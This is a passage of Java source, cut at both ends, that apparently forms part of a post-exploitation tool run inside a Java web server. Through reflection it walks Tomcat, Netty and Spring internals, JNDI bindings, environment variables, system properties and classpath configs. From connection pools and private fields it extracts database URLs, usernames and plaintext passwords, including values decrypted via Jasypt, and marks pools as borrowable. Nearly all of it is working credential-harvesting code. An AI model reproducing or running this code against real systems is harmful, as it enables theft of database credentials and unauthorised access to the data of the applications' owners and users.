                    walkCatalinaContexts(outer, servletContexts, seenCtx, appContexts, ctxLabels, loaders, 0);
                }
                if (cn.indexOf("NettyWebServer") >= 0 || (tn != null && (tn.indexOf("NettyWebServer") >= 0 || tn.indexOf("http-nio") >= 0 || tn.indexOf("XNIO") >= 0))) {
                    walkObjectForSpringContexts(t, seenCtx, appContexts, ctxLabels, loaders, visitedGraph, 0);
                }
            }
        } catch (Throwable ignored) {}
    }

    private static void walkCatalinaContexts(Object container, List servletContexts, IdentityHashMap seenCtx, List appContexts, Map ctxLabels, List loaders, int depth) {
        if (container == null || depth > 6) return;
        Object sc = invokeNoArg(container, "getServletContext");
        if (sc != null) {
            addUniqueObj(servletContexts, sc);
            Object children = invokeNoArg(container, "findChildren");
            if (children instanceof Object[]) {
                Object[] wrappers = (Object[]) children;
                for (int i = 0; i < wrappers.length; i++) {
                    Object svl = readFieldValue(wrappers[i], "instance");
                    if (svl != null) {
                        Object wac = invokeNoArg(svl, "getWebApplicationContext");
                        if (wac != null) addSpringAppContext(wac, "embedded-tomcat", seenCtx, appContexts, ctxLabels, loaders);
                    }
                }
            }
            return;
        }
        Object children = invokeNoArg(container, "findChildren");
        if (children instanceof Object[]) {
            Object[] arr = (Object[]) children;
            for (int i = 0; i < arr.length; i++) {
                walkCatalinaContexts(arr[i], servletContexts, seenCtx, appContexts, ctxLabels, loaders, depth + 1);
            }
        }
    }

    private static void walkObjectForSpringContexts(Object obj, IdentityHashMap seenCtx, List appContexts, Map ctxLabels, List loaders, IdentityHashMap visited, int depth) {
        if (obj == null || depth > 10 || visited.containsKey(obj)) return;
        visited.put(obj, Boolean.TRUE);
        Class cls = obj.getClass();
        String cn = cls.getName();
        if (implementsInterface(cls, "org.springframework.context.ApplicationContext")) {
            addSpringAppContext(obj, "embedded-webserver", seenCtx, appContexts, ctxLabels, loaders);
            return;
        }
        if (cls.isArray()) {
            if (!cls.getComponentType().isPrimitive()) {
                int len = java.lang.reflect.Array.getLength(obj);
                for (int i = 0; i < len && i < 64; i++) {
                    walkObjectForSpringContexts(java.lang.reflect.Array.get(obj, i), seenCtx, appContexts, ctxLabels, loaders, visited, depth + 1);
                }
            }
            return;
        }
        if (obj instanceof java.util.Collection) {
            int cnt = 0;
            for (Iterator it = ((java.util.Collection) obj).iterator(); it.hasNext() && cnt < 64; cnt++) {
                walkObjectForSpringContexts(it.next(), seenCtx, appContexts, ctxLabels, loaders, visited, depth + 1);
            }
            return;
        }
        if (obj instanceof Map) {
            int cnt = 0;
            for (Iterator it = ((Map) obj).values().iterator(); it.hasNext() && cnt < 64; cnt++) {
                walkObjectForSpringContexts(it.next(), seenCtx, appContexts, ctxLabels, loaders, visited, depth + 1);
            }
            return;
        }
        if (!(obj instanceof Thread) && cn.indexOf("springframework") < 0 && cn.indexOf("netty") < 0
            && cn.indexOf("tomcat") < 0 && cn.indexOf("jetty") < 0 && cn.indexOf("undertow") < 0) {
            return;
        }
        Class cur = cls;
        while (cur != null && cur != Object.class) {
            Field[] fs = cur.getDeclaredFields();
            for (int i = 0; i < fs.length; i++) {
                if (java.lang.reflect.Modifier.isStatic(fs[i].getModifiers()) || fs[i].getType().isPrimitive()) continue;
                try {
                    fs[i].setAccessible(true);
                    walkObjectForSpringContexts(fs[i].get(obj), seenCtx, appContexts, ctxLabels, loaders, visited, depth + 1);
                } catch (Throwable ignored) {}
            }
            cur = cur.getSuperclass();
        }
    }

    private static boolean implementsInterface(Class cls, String targetIface) {
        if (cls == null) return false;
        Class cur = cls;
        while (cur != null) {
            if (targetIface.equals(cur.getName())) return true;
            Class[] ifaces = cur.getInterfaces();
            for (int i = 0; i < ifaces.length; i++) {
                if (implementsInterface(ifaces[i], targetIface)) return true;
            }
            cur = cur.getSuperclass();
        }
        return false;
    }

    private static void inspectApplicationContext(Object ctx, String contextLabel, IdentityHashMap seenDs, List candidates, Map decryptCtx) {
        ClassLoader cl = ctx.getClass().getClassLoader();
        // a. DataSource beans
        try {
            Map dsBeans = getBeansOfTypeSafe(ctx, javax.sql.DataSource.class);
            if (dsBeans != null) {
                for (Iterator it = dsBeans.entrySet().iterator(); it.hasNext();) {
                    Map.Entry e = (Map.Entry) it.next();
                    String beanName = String.valueOf(e.getKey());
                    Object bean = e.getValue();
                    if (bean != null) {
                        inspectDataSourceObject(bean, "memory_pool", "spring:bean:" + beanName, beanName, seenDs, candidates, 0,
                            "spring_bean", contextLabel, beanName);
                    }
                }
            }
        } catch (Throwable ignored) {}

        // b. MyBatis SqlSessionFactory
        try {
            Class ssfCls = Class.forName("org.apache.ibatis.session.SqlSessionFactory", false, cl);
            Map ssfBeans = getBeansOfTypeSafe(ctx, ssfCls);
            if (ssfBeans != null) {
                for (Iterator it = ssfBeans.entrySet().iterator(); it.hasNext();) {
                    Map.Entry e = (Map.Entry) it.next();
                    String beanName = String.valueOf(e.getKey());
                    Object ssf = e.getValue();
                    if (ssf == null) continue;
                    Object cfg = invokeNoArg(ssf, "getConfiguration");
                    Object env = cfg != null ? invokeNoArg(cfg, "getEnvironment") : null;
                    Object ds = env != null ? invokeNoArg(env, "getDataSource") : null;
                    if (ds != null) {
                        inspectDataSourceObject(ds, "memory_pool", "mybatis:" + beanName, beanName, seenDs, candidates, 0,
                            "spring_bean", contextLabel, beanName);
                    }
                }
            }
        } catch (Throwable ignored) {}

        // c. JPA EntityManagerFactory / Hibernate SessionFactory
        String[] emfClasses = new String[]{
            "javax.persistence.EntityManagerFactory",
            "jakarta.persistence.EntityManagerFactory",
            "org.hibernate.SessionFactory"
        };
        for (int eIdx = 0; eIdx < emfClasses.length; eIdx++) {
            try {
                Class emfCls = Class.forName(emfClasses[eIdx], false, cl);
                Map emfBeans = getBeansOfTypeSafe(ctx, emfCls);
                if (emfBeans != null) {
                    for (Iterator it = emfBeans.entrySet().iterator(); it.hasNext();) {
                        Map.Entry e = (Map.Entry) it.next();
                        String beanName = String.valueOf(e.getKey());
                        Object emf = e.getValue();
                        if (emf == null) continue;
                        Object propsObj = invokeNoArg(emf, "getProperties");
                        if (propsObj instanceof Map) {
                            Map strProps = new LinkedHashMap();
                            for (Iterator pit = ((Map) propsObj).entrySet().iterator(); pit.hasNext();) {
                                Map.Entry pe = (Map.Entry) pit.next();
                                if (pe.getKey() != null && pe.getValue() != null) {
                                    if (pe.getValue() instanceof javax.sql.DataSource) {
                                        inspectDataSourceObject(pe.getValue(), "memory_pool", "jpa:" + beanName + ":" + pe.getKey(), beanName, seenDs, candidates, 0,
                                            "spring_bean", contextLabel, beanName);
                                    } else {
                                        strProps.put(String.valueOf(pe.getKey()), String.valueOf(pe.getValue()));
                                    }
                                }
                            }
                            extractCandidatesFromFlatProperties(strProps, "memory_pool", "jpa:" + beanName, "high", candidates, decryptCtx);
                        }
                    }
                }
            } catch (Throwable ignored) {}
        }

        // d. Spring Environment PropertySources
        try {
            Object env = invokeNoArg(ctx, "getEnvironment");
            if (env != null) {
                harvestJasyptAndDruidPropsFromEnv(env, decryptCtx);
                Object pss = invokeNoArg(env, "getPropertySources");
                if (pss != null) {
                    Map merged = new LinkedHashMap();
                    Map rawEncrypted = new LinkedHashMap();
                    Object iterObj = invokeNoArg(pss, "iterator");
                    if (iterObj instanceof Iterator) {
                        Iterator it = (Iterator) iterObj;
                        while (it.hasNext()) {
                            Object ps = it.next();
                            if (ps == null) continue;
                            String psName = strVal(invokeNoArg(ps, "getName"));
                            if (psName.indexOf("systemEnvironment") >= 0 || psName.indexOf("systemProperties") >= 0) {
                                continue;
                            }
                            Object namesObj = invokeNoArg(ps, "getPropertyNames");
                            if (namesObj instanceof String[]) {
                                String[] pNames = (String[]) namesObj;
                                for (int pi = 0; pi < pNames.length; pi++) {
                                    String k = pNames[pi];
                                    if (k == null) continue;
                                    harvestDecryptPropPair(k, strVal(invokeOneStr(env, "getProperty", k)), decryptCtx);
                                    if (merged.containsKey(k)) continue;
                                    if (!isDbRelatedPropKey(k)) continue;
                                    try {
                                        Object rawV = invokeOneStr(ps, "getProperty", k);
                                        Object resolvedV = invokeOneStr(env, "getProperty", k);
                                        Object v = resolvedV != null ? resolvedV : rawV;
                                        if (v != null) {
                                            String vStr = String.valueOf(v);
                                            merged.put(k, vStr);
                                            if (rawV != null) {
                                                String rawStr = String.valueOf(rawV).trim();
                                                if (isJasyptWrapped(rawStr) && !isJasyptWrapped(vStr.trim()) && vStr.trim().length() > 0) {
                                                    rawEncrypted.put(k.toLowerCase(Locale.ENGLISH), rawStr);
                                                }
                                            }
                                        }
                                    } catch (Throwable ignored) {}
                                }
                            }
                        }
                    }
                    if (!merged.isEmpty()) {
                        int before = candidates.size();
                        extractCandidatesFromFlatProperties(merged, "framework_config", "spring:environment", "high", candidates, decryptCtx);
                        if (!rawEncrypted.isEmpty()) {
                            for (int ci = before; ci < candidates.size(); ci++) {
                                Map c = (Map) candidates.get(ci);
                                String sd = strVal(c.get("source_detail"));
                                String pfx = "";
                                int hash = sd.indexOf('#');
                                if (hash > 0) pfx = sd.substring(hash + 1).toLowerCase(Locale.ENGLISH);
                                for (Iterator rit = rawEncrypted.entrySet().iterator(); rit.hasNext();) {
                                    Map.Entry re = (Map.Entry) rit.next();
                                    String rk = (String) re.getKey();
                                    if (pfx.length() == 0 || rk.startsWith(pfx + ".")) {
                                        if (strVal(c.get("decrypted_via")).length() == 0 && strVal(c.get("password")).length() > 0) {
                                            c.put("decrypted_via", "jasypt");
                                            c.put("raw_encrypted_value", re.getValue());
                                        }
                                    }
                                }
                            }
                        }
                    }
                }
            }
        } catch (Throwable ignored) {}
    }

    private static Map getBeansOfTypeSafe(Object ctx, Class targetType) {
        try {
            Method m = ctx.getClass().getMethod("getBeansOfType", new Class[]{Class.class, Boolean.TYPE, Boolean.TYPE});
            m.setAccessible(true);
            Object res = m.invoke(ctx, new Object[]{targetType, Boolean.FALSE, Boolean.FALSE});
            if (res instanceof Map) {
                return (Map) res;
            }
        } catch (Throwable ignored) {}
        return null;
    }

    private static void inspectDataSourceObject(Object ds, String sourceType, String sourceDetail, String nameHint,
                                                IdentityHashMap seen, List candidates, int depth,
                                                String locatorSourceType, String contextLabel, String beanName) {
        if (ds == null || depth > 6 || candidates.size() >= MAX_CANDIDATES) {
            return;
        }
        if (seen.containsKey(ds)) {
            return;
        }
        seen.put(ds, Boolean.TRUE);

        // Unwrap Spring AOP proxy
        try {
            Object ts = invokeNoArg(ds, "getTargetSource");
            if (ts != null) {
                Object target = invokeNoArg(ts, "getTarget");
                if (target != null && target != ds) {
                    inspectDataSourceObject(target, sourceType, sourceDetail, nameHint, seen, candidates, depth + 1,
                        locatorSourceType, contextLabel, beanName);
                    return;
                }
            }
        } catch (Throwable ignored) {}

        // Unwrap AbstractRoutingDataSource / DynamicRoutingDataSource
        boolean expandedRouting = false;
        try {
            Object rMap = invokeNoArg(ds, "getResolvedDataSources");
            if (rMap == null) {
                rMap = readFieldValue(ds, "resolvedDataSources");
            }
            if (rMap instanceof Map) {
                for (Iterator it = ((Map) rMap).entrySet().iterator(); it.hasNext();) {
                    Map.Entry e = (Map.Entry) it.next();
                    String k = String.valueOf(e.getKey());
                    if (e.getValue() != null) {
                        expandedRouting = true;
                        inspectDataSourceObject(e.getValue(), sourceType, sourceDetail + "[" + k + "]",
                            nameHint.length() > 0 ? nameHint + ":" + k : k, seen, candidates, depth + 1,
                            locatorSourceType, contextLabel, beanName.length() > 0 ? (beanName + ":" + k) : k);
                    }
                }
            }
            Object defDs = readFieldValue(ds, "resolvedDefaultDataSource");
            if (defDs != null && defDs != ds) {
                expandedRouting = true;
                inspectDataSourceObject(defDs, sourceType, sourceDetail + "[default]", nameHint, seen, candidates, depth + 1,
                    locatorSourceType, contextLabel, beanName.length() > 0 ? (beanName + ":default") : "default");
            }
        } catch (Throwable ignored) {}

        try {
            Object dynMap = invokeNoArg(ds, "getDataSources");
            if (dynMap instanceof Map) {
                for (Iterator it = ((Map) dynMap).entrySet().iterator(); it.hasNext();) {
                    Map.Entry e = (Map.Entry) it.next();
                    String k = String.valueOf(e.getKey());
                    if (e.getValue() != null) {
                        expandedRouting = true;
                        inspectDataSourceObject(e.getValue(), sourceType, sourceDetail + "[" + k + "]",
                            nameHint.length() > 0 ? nameHint + ":" + k : k, seen, candidates, depth + 1,
                            locatorSourceType, contextLabel, beanName.length() > 0 ? (beanName + ":" + k) : k);
                    }
                }
            }
        } catch (Throwable ignored) {}

        // Unwrap DelegatingDataSource / LazyConnectionDataSourceProxy / ItemDataSource
        Object targetDs = invokeNoArg(ds, "getTargetDataSource");
        if (targetDs == null) {
            targetDs = invokeNoArg(ds, "getRealDataSource");
        }
        if (targetDs == null) {
            targetDs = invokeNoArg(ds, "getDataSource");
        }
        if (targetDs != null && targetDs != ds && targetDs instanceof javax.sql.DataSource) {
            inspectDataSourceObject(targetDs, sourceType, sourceDetail, nameHint, seen, candidates, depth + 1,
                locatorSourceType, contextLabel, beanName);
            if (expandedRouting) {
                return;
            }
        }

        String clsName = ds.getClass().getName();
        String poolType = detectPoolType(clsName);

        String url = firstGetterStr(ds, new String[]{"getJdbcUrl", "getUrl", "getURL", "getConnectionUrl", "getConnectionURL"});
        String username = firstGetterStr(ds, new String[]{"getUsername", "getUserName", "getUser"});
        String password = firstGetterStr(ds, new String[]{"getPassword", "getPass"});
        String driverClass = firstGetterStr(ds, new String[]{"getDriverClassName", "getDriverClass", "getDataSourceClassName"});
        String schema = firstGetterStr(ds, new String[]{"getSchema", "getDefaultSchema"});
        String catalog = firstGetterStr(ds, new String[]{"getCatalog", "getDefaultCatalog", "getDatabaseName"});
        String host = firstGetterStr(ds, new String[]{"getServerName", "getHost", "getHostname"});
        String portStr = firstGetterStr(ds, new String[]{"getPortNumber", "getPort"});
        String poolName = firstGetterStr(ds, new String[]{"getPoolName", "getName"});

        // Tomcat JDBC Pool keeps properties on poolProperties
        if (url.length() == 0) {
            Object pp = invokeNoArg(ds, "getPoolProperties");
            if (pp != null) {
                url = firstGetterStr(pp, new String[]{"getUrl", "getJdbcUrl"});
                if (username.length() == 0) username = firstGetterStr(pp, new String[]{"getUsername", "getUserName"});
                if (password.length() == 0) password = firstGetterStr(pp, new String[]{"getPassword"});
                if (driverClass.length() == 0) driverClass = firstGetterStr(pp, new String[]{"getDriverClassName"});
            }
        }

        // Fallback to private fields if getters failed
        if (url.length() == 0) {
            url = firstFieldStr(ds, new String[]{"jdbcUrl", "url", "URL", "connectionUrl"});
        }
        if (username.length() == 0) {
            username = firstFieldStr(ds, new String[]{"username", "userName", "user"});
        }
        if (password.length() == 0) {
            password = firstFieldStr(ds, new String[]{"password", "pass"});
        }
        if (driverClass.length() == 0) {
            driverClass = firstFieldStr(ds, new String[]{"driverClassName", "driverClass"});
        }

        Map extraProps = new LinkedHashMap();
        Object propsObj = invokeNoArg(ds, "getDataSourceProperties");
        if (propsObj == null) propsObj = invokeNoArg(ds, "getConnectProperties");
        if (propsObj == null) propsObj = invokeNoArg(ds, "getConnectionProperties");
        if (propsObj == null) propsObj = invokeNoArg(ds, "getProperties");
        if (propsObj instanceof Properties) {
            Properties p = (Properties) propsObj;
            for (Enumeration en = p.propertyNames(); en.hasMoreElements();) {
                String pk = String.valueOf(en.nextElement());
                String pv = p.getProperty(pk);
                if (pv != null) {
                    extraProps.put(pk, pv);
                }
            }
        } else if (propsObj instanceof Map) {
            for (Iterator it = ((Map) propsObj).entrySet().iterator(); it.hasNext();) {
                Map.Entry pe = (Map.Entry) it.next();
                if (pe.getKey() != null && pe.getValue() != null) {
                    extraProps.put(String.valueOf(pe.getKey()), String.valueOf(pe.getValue()));
                }
            }
        } else if (propsObj instanceof String) {
            parseSemicolonPropsInto((String) propsObj, extraProps);
        }

        if (url.length() == 0 && extraProps.containsKey("url")) {
            url = strVal(extraProps.get("url"));
        }
        if (username.length() == 0 && extraProps.containsKey("user")) {
            username = strVal(extraProps.get("user"));
        }
        if (password.length() == 0 && extraProps.containsKey("password")) {
            password = strVal(extraProps.get("password"));
        }

        if (url.length() == 0 && host.length() == 0 && catalog.length() == 0) {
            return;
        }

        Map cand = newCandidate(sourceType, sourceDetail, "high");
        cand.put("pool_type", poolType);
        cand.put("name_hint", poolName.length() > 0 ? poolName : (nameHint.length() > 0 ? nameHint : poolType));
        if (url.length() > 0) cand.put("url", url);
        if (host.length() > 0) cand.put("host", host);
        int port = parsePort(portStr);
        if (port > 0) cand.put("port", new Integer(port));
        if (catalog.length() > 0) cand.put("database", catalog);
        if (schema.length() > 0) cand.put("schema", schema);
        if (username.length() > 0) cand.put("username", username);
        if (password.length() > 0) cand.put("password", password);
        if (driverClass.length() > 0) cand.put("driver_class", driverClass);
        if (!extraProps.isEmpty()) cand.put("properties", extraProps);

        Map locator = new LinkedHashMap();
        locator.put("source_type", locatorSourceType != null && locatorSourceType.length() > 0 ? locatorSourceType : "spring_bean");
        locator.put("context_label", contextLabel != null ? contextLabel : "");
        locator.put("bean_name", beanName != null && beanName.length() > 0 ? beanName : nameHint);
        locator.put("pool_class", clsName);
        if (url.length() > 0) locator.put("jdbc_url", url);
        if (driverClass.length() > 0) locator.put("driver_class", driverClass);
        locator.put("identity_hash", Integer.toHexString(System.identityHashCode(ds)));
        cand.put("pool_locator", locator);
        cand.put("borrowable", Boolean.TRUE);
        candidates.add(cand);
    }

    private static String detectPoolType(String clsName) {
        String low = clsName.toLowerCase(Locale.ENGLISH);
        if (low.indexOf("hikari") >= 0) return "hikari";
        if (low.indexOf("druid") >= 0) return "druid";
        if (low.indexOf("dbcp2") >= 0) return "dbcp2";
        if (low.indexOf("dbcp") >= 0) return "dbcp";
        if (low.indexOf("tomcat.jdbc") >= 0) return "tomcat-jdbc";
        if (low.indexOf("c3p0") >= 0) return "c3p0";
        if (low.indexOf("springframework") >= 0) return "spring";
        int dot = clsName.lastIndexOf('.');
        return dot >= 0 ? clsName.substring(dot + 1) : clsName;
    }

    // ==================== JNDI Inspection ====================

    private static void inspectJndiDataSources(List candidates, List warnings) {
        Object ic = null;
        try {
            Class icCls = Class.forName("javax.naming.InitialContext");
            ic = icCls.newInstance();
            IdentityHashMap seen = new IdentityHashMap();
            String[] roots = new String[]{"java:comp/env/jdbc", "java:comp/env", "jdbc", "java:/jdbc"};
            for (int i = 0; i < roots.length; i++) {
                probeJndiContext(ic, roots[i], seen, candidates, 0);
            }
        } catch (Throwable ignored) {
        } finally {
            if (ic != null) {
                invokeNoArg(ic, "close");
            }
        }
    }

    private static void probeJndiContext(Object ic, String prefix, IdentityHashMap seen, List candidates, int depth) {
        if (depth > 2) return;
        Object ne = null;
        try {
            Method listBindings = ic.getClass().getMethod("listBindings", new Class[]{String.class});
            ne = listBindings.invoke(ic, new Object[]{prefix});
            if (ne == null) return;
            Method hasMore = ne.getClass().getMethod("hasMore", new Class[0]);
            Method next = ne.getClass().getMethod("next", new Class[0]);
            while (Boolean.TRUE.equals(hasMore.invoke(ne, new Object[0]))) {
                Object binding = next.invoke(ne, new Object[0]);
                if (binding == null) continue;
                String bName = strVal(invokeNoArg(binding, "getName"));
                Object bObj = invokeNoArg(binding, "getObject");
                if (bObj == null) continue;
                String full = prefix.endsWith("/") ? (prefix + bName) : (prefix + "/" + bName);
                if (bObj instanceof javax.sql.DataSource) {
                    inspectDataSourceObject(bObj, "jndi", "jndi:" + full, bName, seen, candidates, 0,
                        "jndi", "jndi", full);
                } else if (bObj.getClass().getName().indexOf("Context") >= 0 && bName.length() > 0 && depth < 2) {
                    probeJndiContext(ic, full, seen, candidates, depth + 1);
                }
            }
        } catch (Throwable ignored) {
        } finally {
            if (ne != null) {
                invokeNoArg(ne, "close");
            }
        }
    }

    // ==================== Environment Variables & System Properties ====================

    private static void inspectEnvAndSysProps(List candidates, Map decryptCtx) {
        Map envMap = new LinkedHashMap();
        try {
            Map rawEnv = System.getenv();
            if (rawEnv != null) {
                envMap.putAll(rawEnv);
            }
        } catch (Throwable ignored) {}
        for (Iterator it = envMap.entrySet().iterator(); it.hasNext();) {
            Map.Entry e = (Map.Entry) it.next();
            harvestDecryptPropPair(strVal(e.getKey()), strVal(e.getValue()), decryptCtx);
        }
        extractCandidatesFromEnvMap(envMap, "env_var", "env:", "high", candidates);

        Map sysMap = new LinkedHashMap();
        try {
            Properties sp = System.getProperties();
            if (sp != null) {
                for (Enumeration en = sp.propertyNames(); en.hasMoreElements();) {
                    String k = String.valueOf(en.nextElement());
                    String v = sp.getProperty(k);
                    if (v != null) {
                        sysMap.put(k, v);
                        harvestDecryptPropPair(k, v, decryptCtx);
                    }
                }
            }
        } catch (Throwable ignored) {}
        extractCandidatesFromFlatProperties(sysMap, "env_var", "sysprop:", "medium", candidates, decryptCtx);
        extractCandidatesFromEnvMap(sysMap, "env_var", "sysprop:", "medium", candidates);
    }

    private static void extractCandidatesFromEnvMap(Map rawMap, String sourceType, String detailPrefix, String baseConf, List candidates) {
        if (rawMap == null || rawMap.isEmpty()) return;

        // Track grouped env prefixes (e.g. MYSQL_*, POSTGRESQL_*, PG*, SPRING_DATASOURCE_*, DATABASE_*, DB_*, ORACLE_*, SQLSERVER_*, KINGBASE_*, GAUSSDB_*, DM_*)
        Map groups = new LinkedHashMap();
        Map directUrlKeys = new HashMap();

        for (Iterator it = rawMap.entrySet().iterator(); it.hasNext();) {
            Map.Entry e = (Map.Entry) it.next();
            String k = strVal(e.getKey()).trim();
            String v = strVal(e.getValue()).trim();
            if (k.length() == 0 || v.length() == 0) continue;
            String up = k.toUpperCase(Locale.ENGLISH);

            // Handle PostgreSQL libpq PG* without underscore
            if (up.equals("PGHOST") || up.equals("PGPORT") || up.equals("PGDATABASE") || up.equals("PGUSER") || up.equals("PGPASSWORD")) {
                String suffix = up.substring(2);
                putEnvGroupField(groups, "PG", suffix, v, k);
                continue;
            }

            // Direct URL value check
            if (looksLikeDbUrl(v)) {
                String pfx = extractEnvUrlPrefix(up);
                if (pfx.length() > 0) {
                    putEnvGroupField(groups, pfx, "URL", v, k);
                    directUrlKeys.put(k, Boolean.TRUE);
                    continue;
                }
                Map cand = newCandidate(sourceType, detailPrefix + k, baseConf);
                cand.put("name_hint", k);
                cand.put("url", v);
                candidates.add(cand);
                directUrlKeys.put(k, Boolean.TRUE);
                continue;
            }

            // Grouped <PREFIX>_<FIELD>
            String[] pf = splitEnvPrefixField(up);
            if (pf != null) {
                putEnvGroupField(groups, pf[0], pf[1], v, k);
            }
        }

        // Materialize groups
        for (Iterator it = groups.entrySet().iterator(); it.hasNext();) {
            Map.Entry e = (Map.Entry) it.next();
            String prefix = (String) e.getKey();
            Map fields = (Map) e.getValue();
            String url = firstMapStr(fields, new String[]{"JDBC_URL", "URL", "DSN", "CONNSTR", "CONNECTION_STRING", "URI"});
            String host = firstMapStr(fields, new String[]{"HOST", "HOSTNAME", "SERVER", "ADDR"});
            String portStr = firstMapStr(fields, new String[]{"PORT"});
            String db = firstMapStr(fields, new String[]{"DATABASE", "DB", "DBNAME", "NAME", "SID", "SERVICE_NAME"});
            String schema = firstMapStr(fields, new String[]{"SCHEMA"});
            String path = firstMapStr(fields, new String[]{"PATH", "FILE"});
            String user = firstMapStr(fields, new String[]{"USERNAME", "USER", "UID"});
            String pass = firstMapStr(fields, new String[]{"PASSWORD", "PASS", "PWD"});
            String driver = firstMapStr(fields, new String[]{"DRIVER_CLASS_NAME", "DRIVER_CLASS", "DRIVER"});

            boolean hasStrongSignal = url.length() > 0 || path.length() > 0
                || (host.length() > 0 && (isKnownDbPrefix(prefix) || db.length() > 0 || user.length() > 0 || pass.length() > 0 || portStr.length() > 0));
            if (!hasStrongSignal) {
                continue;
            }
            if (url.length() > 0 && !looksLikeDbUrl(url) && host.length() == 0 && path.length() == 0) {
                if (!isKnownDbPrefix(prefix)) {
                    continue;
                }
            }

            String keysUsed = strVal(fields.get("__keys__"));
            Map cand = newCandidate(sourceType, detailPrefix + (keysUsed.length() > 0 ? keysUsed : prefix + "_*"),
                (url.length() > 0 || (host.length() > 0 && (user.length() > 0 || db.length() > 0))) ? baseConf : "medium");
            cand.put("name_hint", prefix.toLowerCase(Locale.ENGLISH));
            String engHint = inferEngineFromPrefix(prefix);
            if (engHint.length() > 0) cand.put("engine", engHint);
            if (url.length() > 0) cand.put("url", url);
            if (host.length() > 0) cand.put("host", host);
            int port = parsePort(portStr);
            if (port > 0) cand.put("port", new Integer(port));
            if (db.length() > 0) cand.put("database", db);
            if (schema.length() > 0) cand.put("schema", schema);
            if (path.length() > 0) cand.put("path", path);
            if (user.length() > 0) cand.put("username", user);
            if (pass.length() > 0) cand.put("password", pass);
            if (driver.length() > 0) cand.put("driver_class", driver);
            candidates.add(cand);
        }
    }

    private static void putEnvGroupField(Map groups, String prefix, String field, String val, String origKey) {
        Map g = (Map) groups.get(prefix);
        if (g == null) {
            g = new LinkedHashMap();
            groups.put(prefix, g);
        }
        if (!g.containsKey(field)) {
            g.put(field, val);
        }
        String prev = strVal(g.get("__keys__"));
        if (prev.length() == 0) {
            g.put("__keys__", origKey);
        } else if (prev.length() < 120 && prev.indexOf(origKey) < 0) {
            g.put("__keys__", prev + "," + origKey);
        }
    }

    private static String extractEnvUrlPrefix(String upKey) {
        String[] suffixes = new String[]{"_JDBC_URL", "_CONNECTION_STRING", "_CONNSTR", "_URL", "_URI", "_DSN"};
        for (int i = 0; i < suffixes.length; i++) {
            if (upKey.endsWith(suffixes[i]) && upKey.length() > suffixes[i].length()) {
                return upKey.substring(0, upKey.length() - suffixes[i].length());
            }
        }
        return "";
    }

    private static String[] splitEnvPrefixField(String upKey) {
        String[] suffixes = new String[]{
            "_JDBC_URL", "_DRIVER_CLASS_NAME", "_DRIVER_CLASS", "_CONNECTION_STRING",
            "_SERVICE_NAME", "_USERNAME", "_PASSWORD", "_DATABASE", "_HOSTNAME",
            "_CONNSTR", "_DBNAME", "_SCHEMA", "_DRIVER", "_SERVER",
            "_URL", "_URI", "_DSN", "_HOST", "_PORT", "_USER", "_PASS", "_PWD", "_UID",
            "_DB", "_SID", "_PATH", "_FILE", "_NAME"
        };
        for (int i = 0; i < suffixes.length; i++) {
            String suf = suffixes[i];
            if (upKey.endsWith(suf) && upKey.length() > suf.length()) {
                String pfx = upKey.substring(0, upKey.length() - suf.length());
                String fld = suf.substring(1);
                if (isKnownDbPrefix(pfx) || pfx.endsWith("_DB") || pfx.endsWith("_DATASOURCE") || pfx.endsWith("_JDBC")) {
                    return new String[]{pfx, fld};
                }
                // Also accept custom prefixes for JDBC_URL/URL/HOST/USER/PASS so e.g. APP_MYSQL_URL works
                if (pfx.indexOf("DB") >= 0 || pfx.indexOf("SQL") >= 0 || pfx.indexOf("PG") >= 0
                    || pfx.indexOf("ORACLE") >= 0 || pfx.indexOf("DATASOURCE") >= 0 || pfx.indexOf("JDBC") >= 0
                    || pfx.indexOf("KINGBASE") >= 0 || pfx.indexOf("GAUSS") >= 0 || pfx.indexOf("DAMENG") >= 0
                    || pfx.indexOf("MARIADB") >= 0 || pfx.indexOf("H2") >= 0 || pfx.indexOf("DERBY") >= 0) {
                    return new String[]{pfx, fld};
                }
            }
        }
        return null;
    }

    private static boolean isKnownDbPrefix(String pfx) {
        return "SPRING_DATASOURCE".equals(pfx) || "DATABASE".equals(pfx) || "DB".equals(pfx) || "JDBC".equals(pfx)
            || "DATASOURCE".equals(pfx) || "MYSQL".equals(pfx) || "MARIADB".equals(pfx)
            || "PG".equals(pfx) || "POSTGRES".equals(pfx) || "POSTGRESQL".equals(pfx)
            || "ORACLE".equals(pfx) || "SQLSERVER".equals(pfx) || "MSSQL".equals(pfx)
            || "KINGBASE".equals(pfx) || "KINGBASE8".equals(pfx)
            || "GAUSSDB".equals(pfx) || "OPENGAUSS".equals(pfx)
            || "DM".equals(pfx) || "DAMENG".equals(pfx)
            || "H2".equals(pfx) || "HSQLDB".equals(pfx) || "DERBY".equals(pfx) || "SQLITE".equals(pfx);
    }

    private static String inferEngineFromPrefix(String pfx) {
        String up = pfx.toUpperCase(Locale.ENGLISH);
        if (up.indexOf("MARIADB") >= 0) return "mariadb";
        if (up.indexOf("GAUSSDB_MYSQL") >= 0) return "gaussdb_mysql";
        if (up.indexOf("MYSQL") >= 0) return "mysql";
        if (up.indexOf("OPENGAUSS") >= 0) return "opengauss";
        if (up.indexOf("GAUSS") >= 0) return "gaussdb";
        if (up.indexOf("KINGBASE") >= 0) return "kingbase";
        if (up.indexOf("POSTGRES") >= 0 || "PG".equals(up) || up.startsWith("PG_")) return "postgresql";
        if (up.indexOf("ORACLE") >= 0) return "oracle";
        if (up.indexOf("SQLSERVER") >= 0 || up.indexOf("MSSQL") >= 0) return "sqlserver";
        if (up.indexOf("SQLITE") >= 0) return "sqlite";
        if ("DM".equals(up) || up.startsWith("DM_") || up.indexOf("DAMENG") >= 0) return "dm";
        if ("H2".equals(up) || up.startsWith("H2_") || up.indexOf("HSQL") >= 0 || up.indexOf("DERBY") >= 0) return "generic";
        return "";
    }

    // ==================== Classpath & Filesystem Config Inspection ====================

    private static void inspectClasspathConfigs(List loaders, List roots, int maxFiles, int[] scannedCount, List candidates, Map decryptCtx, List warnings) {
        Map seenUrls = new HashMap();
        for (int ci = 0; ci < CLASSPATH_CONFIGS.length && scannedCount[0] < maxFiles; ci++) {
            String resName = CLASSPATH_CONFIGS[ci];
            for (int li = 0; li < loaders.size() && scannedCount[0] < maxFiles; li++) {
                ClassLoader cl = (ClassLoader) loaders.get(li);
                if (cl == null) continue;
                try {
                    Enumeration urls = cl.getResources(resName);
                    while (urls != null && urls.hasMoreElements() && scannedCount[0] < maxFiles) {
                        URL u = (URL) urls.nextElement();
                        if (u == null) continue;
                        String uStr = u.toExternalForm();
                        if (seenUrls.containsKey(uStr)) continue;
                        seenUrls.put(uStr, Boolean.TRUE);
